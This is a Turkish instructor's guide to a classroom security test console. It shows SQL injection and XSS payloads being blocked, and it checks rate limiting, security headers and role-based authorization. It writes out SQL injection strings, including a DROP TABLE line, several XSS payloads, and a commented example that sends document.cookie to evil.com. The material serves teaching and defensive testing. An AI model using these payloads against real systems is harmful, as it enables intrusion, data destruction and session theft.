# ?? Siber Güvenlik Dersi - Test Konsolu Kullaným Kýlavuzu

## ?? Baþlangýç

### 1. Projeyi Çalýþtýrýn
```bash
cd SiberGuvenlikWebAPI
dotnet run
```

### 2. Tarayýcýda Açýn
```
https://localhost:5001
```

Otomatik olarak test konsoluna yönlendirileceksiniz.

---

## ?? Test Konsolu Kullanýmý

### Ana Ekran Bileþenleri

#### ?? API Konfigürasyonu
- **API URL**: Varsayýlan `https://localhost:5001` (gerekirse deðiþtirin)
- **Token**: Giriþ yaptýktan sonra otomatik dolar

#### ?? Sekmeler
1. **?? Authentication** - Login, Register, User Info
2. **?? SQL Injection** - SQL saldýrý testleri
3. **?? XSS** - Cross-Site Scripting testleri
4. **?? MITM** - Man-in-the-Middle testleri
5. **?? Rate Limiting** - DDoS/Brute Force testleri
6. **??? Secure Data** - Role-based authorization testleri
7. **?? Özet** - Genel güvenlik özeti

---

## ?? Authentication Testleri

### Adým 1: Giriþ Yapýn
1. **Authentication** sekmesine gidin
2. Kullanýcý adý: `admin`, Þifre: `Admin123` (veya `user`/`User123`)
3. **?? Giriþ Yap** butonuna týklayýn
4. Token otomatik olarak kaydedilir

**Baþarýlý Giriþ:**
```json
{
  "success": true,
  "message": "? Giriþ baþarýlý!",
  "user": {
    "id": 1,
    "username": "admin",
    "role": "Admin"
  },
  "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."
}
```

### Adým 2: Brute Force Testi
1. **?? Brute Force Test** butonuna týklayýn
2. API 6 yanlýþ þifre denemesi yapar
3. 5. veya 6. denemede **429 Too Many Requests** hatasý almalýsýnýz

**Beklenen Sonuç:**
```json
{
  "success": true,
  "message": "? Rate limiting çalýþýyor! 6. denemede engellendi.",
  "status": 429
}
```

### Adým 3: Zayýf Þifre Testi
1. **Register** bölümüne gidin
2. **?? Zayýf Þifre Test** butonuna týklayýn
3. API þifreyi reddetmeli

**Beklenen Hata:**
```json
{
  "message": "Geçersiz istek",
  "errors": {
    "Password": [
      "Þifre en az 1 büyük, 1 küçük harf ve 1 rakam içermeli"
    ]
  }
}
```

---

## ?? SQL Injection Testleri

### Hazýr Pattern'leri Kullanýn

1. **SQL Injection** sekmesine gidin
2. Hazýr saldýrý pattern'lerinden birini seçin:
   - `' OR '1'='1` (Classic Bypass)
   - `'; DROP TABLE users--` (Drop Table)
   - `UNION SELECT * FROM users` (Union Select)

3. **?? Test Et** butonuna týklayýn

**Beklenen Sonuç (Engelleme):**
```json
{
  "message": "? SQL Injection ENGELLENDÝ!",
  "attemptedPattern": "' OR '1'='1",
  "response": {
    "error": "Güvenlik ihlali tespit edildi",
    "message": "Þüpheli SQL pattern algýlandý"
  }
}
```

### Özel Pattern Testi
1. **SQL Query Test** alanýna kendi pattern'inizi yazýn
2. Örnek: `admin'--` veya `1=1`
3. **?? Test Et** butonuna týklayýn

---

## ?? XSS Testleri

### Script Tag Testi

1. **XSS** sekmesine gidin
2. Hazýr pattern'lerden **Basic Script** seçin: `<script>alert('XSS')</script>`
3. **?? Test Et** butonuna týklayýn

**Beklenen Sonuç:**
```json
{
  "message": "? XSS Saldýrýsý ENGELLENDÝ!",
  "attemptedPayload": "<script>alert('XSS')</script>",
  "response": {
    "error": "Güvenlik ihlali tespit edildi",
    "message": "Zararlý içerik algýlandý"
  }
}
```

### Diðer XSS Pattern'leri
- **Image Error**: `<img src=x onerror=alert(1)>`
- **Iframe**: `<iframe src='evil.com'></iframe>`
- **JavaScript Protocol**: `javascript:alert(document.cookie)`
- **Event Handler**: `<div onclick='alert(1)'>Click</div>`

Hepsi engellenmelidir!

---

## ?? MITM Testleri

### Security Header'larý Kontrol Edin

1. **MITM** sekmesine gidin
2. **??? Security Header'larý Göster** butonuna týklayýn

**Göreceðiniz Header'lar:**
```json
{
  "strict-transport-security": "max-age=31536000; includeSubDomains",
  "x-content-type-options": "nosniff",
  "x-frame-options": "DENY",
  "x-xss-protection": "1; mode=block",
  "content-security-policy": "default-src 'self'; ...",
  "referrer-policy": "strict-origin-when-cross-origin",
  "permissions-policy": "camera=(), microphone=(), ...",
  "expect-ct": "max-age=86400, enforce"
}
```

### HTTPS Kontrolü

**Önemli:** Tarayýcý HTTP baðlantýlarýný otomatik engelleyebilir (Mixed Content).

**Manuel Test (Terminal):**
```bash
# HTTP testi - Reddedilmeli
curl http://localhost:5000/api/auth/health

# Sonuç: 403 Forbidden
```

---

## ?? Rate Limiting Testleri

### Otomatik Test

1. **Rate Limiting** sekmesine gidin
2. **Ýstek Sayýsý**: `35` (30'dan fazla olmalý)
3. **Gecikme**: `100` ms
4. **?? Rate Limit Test Baþlat** butonuna týklayýn

**Ýlerleme:**
```
Ýlerleme: 30/35 | Baþarýlý: 30 | Engellenen: 0
Ýlerleme: 31/35 | Baþarýlý: 30 | Engellenen: 1
```

**Beklenen Sonuç:**
```json
{
  "message": "? Rate Limiting ÇALIÞIYOR! 31. istekte engellendi.",
  "totalRequests": 31,
  "successfulRequests": 30,
  "blockedRequests": 1
}
```

---

## ??? Secure Data Testleri

### Role-Based Authorization

#### 1. User Olarak Test Edin
```
1. user/User123 ile giriþ yapýn
2. ?? Public Data ? ? Eriþim var
3. ?? User Data ? ? Eriþim var
4. ?? Admin Data ? ? 403 Forbidden
```

**Admin endpoint testi (User token ile):**
```json
{
  "message": "? Authorization ÇALIÞIYOR! Admin yetkisi gerekli.",
  "yourRole": "User",
  "requiredRole": "Admin"
}
```

#### 2. Admin Olarak Test Edin
```
1. admin/Admin123 ile giriþ yapýn
2. ?? Public Data ? ? Eriþim var
3. ?? User Data ? ? Eriþim var
4. ?? Admin Data ? ? Eriþim var
```

### Secure Upload (XSS Testi)

1. **Secure Data** sekmesindeki **Secure Upload** bölümüne gidin
2. **?? XSS ile Yükle** butonuna týklayýn
3. API zararlý içeriði engellemeli

**Beklenen Sonuç:**
```json
{
  "message": "? XSS Saldýrýsý ENGELLENDÝ!",
  "response": {
    "error": "Güvenlik ihlali tespit edildi",
    "message": "Zararlý içerik algýlandý"
  }
}
```

---

## ?? Özet Testleri

### Güvenlik Özeti

1. **Özet** sekmesine gidin
2. **?? Özeti Getir** butonuna týklayýn

**Göreceðiniz Bilgiler:**
```json
{
  "implementedSecurity": [
    "? JWT Authentication (Bearer Token)",
    "? BCrypt Password Hashing",
    "? Rate Limiting (IP-based)",
    "? HTTPS Enforcement",
    "? Security Headers",
    "? XSS Protection Middleware",
    "? SQL Injection Protection Middleware",
    "? MITM Protection",
    "? CORS Policy",
    "? Input Validation",
    "? Role-based Authorization",
    "? Logging & Monitoring"
  ]
}
```

### Tam Test Paketi

**?? Tam Test Paketi Çalýþtýr** butonu:
- Health Check
- SQL Injection testi
- XSS testi
- Security Summary

Tüm testleri otomatik çalýþtýrýr ve sonuçlarý gösterir.

### Saldýrý Simülasyonu

**?? Saldýrý Simülasyonu** butonu:
- Birden fazla SQL Injection denemesi
- Birden fazla XSS denemesi
- Özet rapor

**Örnek Sonuç:**
```json
{
  "totalAttacks": 5,
  "blockedAttacks": 5,
  "failedAttacks": 0,
  "attacks": [
    { "type": "SQL Injection", "payload": "' OR '1'='1", "blocked": true },
    { "type": "SQL Injection", "payload": "'; DROP TABLE--", "blocked": true },
    { "type": "XSS", "payload": "<script>alert(1)</script>", "blocked": true }
  ]
}
```

---

## ?? Derste Gösterim Senaryosu

### Senaryo 1: JWT Authentication (5 dakika)

1. **Login ekranýný gösterin**
   - `admin/Admin123` ile giriþ yapýn
   - Token'ý kopyalayýn ve [jwt.io](https://jwt.io)'da decode edin
   - Header, Payload, Signature yapýsýný açýklayýn

2. **User Info endpoint**
   - Token ile kullanýcý bilgilerini çekin
   - Token olmadan deneme yapýn (401 Unauthorized)

### Senaryo 2: SQL Injection (5 dakika)

1. **SQL Injection sekmesini açýn**
2. **Classic Bypass** pattern'ini seçin: `' OR '1'='1`
3. Test edin ve engellendiðini gösterin
4. **Whiteboard'da açýklayýn:**
   ```sql
   -- Normal sorgu
   SELECT * FROM users WHERE username = 'admin' AND password = 'xxx'
   
   -- SQL Injection denemesi
   SELECT * FROM users WHERE username = 'admin' OR '1'='1' AND password = 'xxx'
   -- Sonuç: Tüm kullanýcýlar döner!
   ```

### Senaryo 3: XSS Attack (5 dakika)

1. **XSS sekmesini açýn**
2. **Script tag** pattern'ini test edin
3. Engellendiðini gösterin
4. **Tarayýcý console'unda açýklayýn:**
   ```javascript
   // Saldýrganýn amacý:
   // <script>
   //   fetch('evil.com?cookie=' + document.cookie)
   // </script>
   ```

### Senaryo 4: Rate Limiting (3 dakika)

1. **Brute Force Test** butonuna týklayýn
2. 6 yanlýþ deneme yapýldýðýný gösterin
3. 429 hatasý aldýðýný gösterin
4. **Gerçek hayat:** Botlar saniyede 100+ deneme yapar

### Senaryo 5: MITM & HTTPS (3 dakika)

1. **Security Headers** butonuna týklayýn
2. HSTS header'ýný gösterin
3. **Açýklayýn:** 
   - HTTPS olmadan ? Þifreler açýk gider
   - HSTS ? Tarayýcý 1 yýl HTTPS zorlar

### Senaryo 6: Authorization (2 dakika)

1. **User token** ile Admin endpoint'e eriþin
2. 403 Forbidden aldýðýný gösterin
3. **Admin token** ile tekrar deneyin
4. Baþarýlý olduðunu gösterin

---

## ?? Sorun Giderme

### HTTPS Sertifika Hatasý
```bash
dotnet dev-certs https --trust
```

### CORS Hatasý
- Test konsolunu `https://localhost:5001` üzerinden açtýðýnýzdan emin olun
- `file://` protokolü çalýþmaz

### API'ye Ulaþýlamýyor
1. API çalýþýyor mu kontrol edin: `dotnet run`
2. Port doðru mu: `https://localhost:5001`
3. Firewall/Antivirus kontrolü

### Rate Limit Test Çalýþmýyor
- Gecikmeyi azaltýn (örn: 50ms)
- Ýstek sayýsýný artýrýn (örn: 40)
- Rate limit sýfýrlanana kadar bekleyin (1 dakika)

---

## ?? Ýpuçlarý

### Derste En Çok Ýlgi Çeken Testler
1. ? **Brute Force** - Görsel olarak dramatik
2. ? **SQL Injection** - Whiteboard ile açýklamak kolay
3. ? **XSS** - Browser console ile göstermek etkili
4. ? **Authorization** - Role farkýný göstermek önemli

### Test Sýrasý Önerisi
```
1. Health Check ? API çalýþýyor mu?
2. Login ? Token al
3. SQL Injection ? Saldýrýyý engelle
4. XSS ? Saldýrýyý engelle
5. Rate Limiting ? Brute force engelle
6. Authorization ? Role kontrolü
7. Security Summary ? Genel özet
```

### Öðrencilere Ödev
- Test konsolunu açýn
- Her sekmedeki tüm testleri yapýn
- Ekran görüntüsü alýn
- Hangi güvenlik önleminin neden önemli olduðunu açýklayýn (1 sayfa rapor)

---

**?? Baþarýlý Testler Dileriz!**

Sorularýnýz için: Konsoldaki her test otomatik loglanýr, tarayýcý Developer Tools ? Console'dan detaylarý görebilirsiniz.
